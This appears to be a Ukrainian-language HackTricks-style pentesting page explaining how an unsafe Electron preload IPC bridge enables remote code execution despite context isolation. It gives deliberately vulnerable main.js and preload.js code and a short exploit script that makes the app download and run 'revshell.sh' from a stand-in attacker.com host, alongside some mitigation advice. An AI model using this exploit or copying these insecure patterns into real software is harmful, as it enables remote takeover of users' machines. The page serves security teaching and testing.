# Electron contextIsolation RCE via IPC

{{#include ../../banners/hacktricks-training.md}}

Ізоляція контексту не робить небезпечний preload bridge безпечним. Якщо preload надає renderer-контенту доступ до привілейованого IPC, XSS або скомпрометований renderer може викликати цей bridge; RCE залежить від перевірки даних і можливостей відповідного обробника main process. Electron рекомендує надавати окремий вузькоспеціалізований метод для кожної операції, перевіряти відправників IPC і ніколи не відкривати доступ до примітивів IPC.<sup>[[3]](#references)[[4]](#references)</sup>

**Більшість цих прикладів взято звідси** [**https://www.youtube.com/watch?v=xILfQGkLXQo**](https://www.youtube.com/watch?v=xILfQGkLXQo). Перегляньте відео, щоб дізнатися більше.<sup>[[1]](#references)</sup>

## Приклад 0

Приклад із [https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21) (у цих слайдах наведено повний приклад того, як у MS Teams використали XSS для RCE; це лише дуже простий приклад):<sup>[[2]](#references)</sup>

<figure><img src="../../images/image (9) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

## Приклад 1

Зверніть увагу, як `main.js` прослуховує `getUpdate` і **завантажить та виконає будь-який URL**, який буде передано.\
Також зверніть увагу, як `preload.js` **надає доступ до будь-якої події IPC** з main.

```javascript
// Part of code of main.js
ipcMain.on("getUpdate", (event, url) => {
  console.log("getUpdate: " + url)
  mainWindow.webContents.downloadURL(url)
  mainWindow.download_url = url
})

mainWindow.webContents.session.on(
  "will-download",
  (event, item, webContents) => {
    console.log("downloads path=" + app.getPath("downloads"))
    console.log("mainWindow.download_url=" + mainWindow.download_url)
    url_parts = mainWindow.download_url.split("/")
    filename = url_parts[url_parts.length - 1]
    mainWindow.downloadPath = app.getPath("downloads") + "/" + filename
    console.log("downloadPath=" + mainWindow.downloadPath)
    // Set the save path, making Electron not to prompt a save dialog.
    item.setSavePath(mainWindow.downloadPath)

    item.on("updated", (event, state) => {
      if (state === "interrupted") {
        console.log("Download is interrupted but can be resumed")
      } else if (state === "progressing") {
        if (item.isPaused()) console.log("Download is paused")
        else console.log(`Received bytes: ${item.getReceivedBytes()}`)
      }
    })

    item.once("done", (event, state) => {
      if (state === "completed") {
        console.log("Download successful, running update")
        fs.chmodSync(mainWindow.downloadPath, 0755)
        var child = require("child_process").execFile
        child(mainWindow.downloadPath, function (err, data) {
          if (err) {
            console.error(err)
            return
          }
          console.log(data.toString())
        })
      } else console.log(`Download failed: ${state}`)
    })
  }
)
```

```javascript
// Part of code of preload.js
window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```

Exploit:

```html
<script>
  electronSend("getUpdate", "https://attacker.com/path/to/revshell.sh")
</script>
```

## Приклад 2

Якщо preload надає доступ до `shell.openExternal` без перевірки схеми й адреси призначення, дані, якими керує renderer, можуть запускати зареєстровані зовнішні обробники. Чи призведе це до виконання коду, залежить від платформи, встановлених обробників, схеми та версії Electron; обмежте доступ явним списком дозволених очікуваних адрес `https:`.<sup>[[3]](#references)</sup>

```javascript
// Part of preload.js code
window.electronOpenInBrowser = (url) => {
  shell.openExternal(url)
}
```

## Приклад 3

Якщо preload відкриває необмежену взаємодію з основним процесом, XSS може надсилати довільні назви каналів і дані. Наслідки залежать від зареєстрованих обробників IPC та їхніх перевірок авторизації.

```javascript
window.electronListen = (event, cb) => {
  ipcRenderer.on(event, cb)
}

window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```


## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Воркшоп із XSS і RCE у сучасних desktop-застосунках](https://www.youtube.com/watch?v=xILfQGkLXQo)
- [2] [Як я зламав Microsoft Teams і отримав $150,000 на Pwn2Own](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own)
- [3] [Electron — контрольний список безпеки](https://www.electronjs.org/docs/latest/tutorial/security)
- [4] [Electron — ізоляція контексту та безпечне надання API](https://www.electronjs.org/docs/latest/tutorial/context-isolation)

{{#include ../../banners/hacktricks-training.md}}
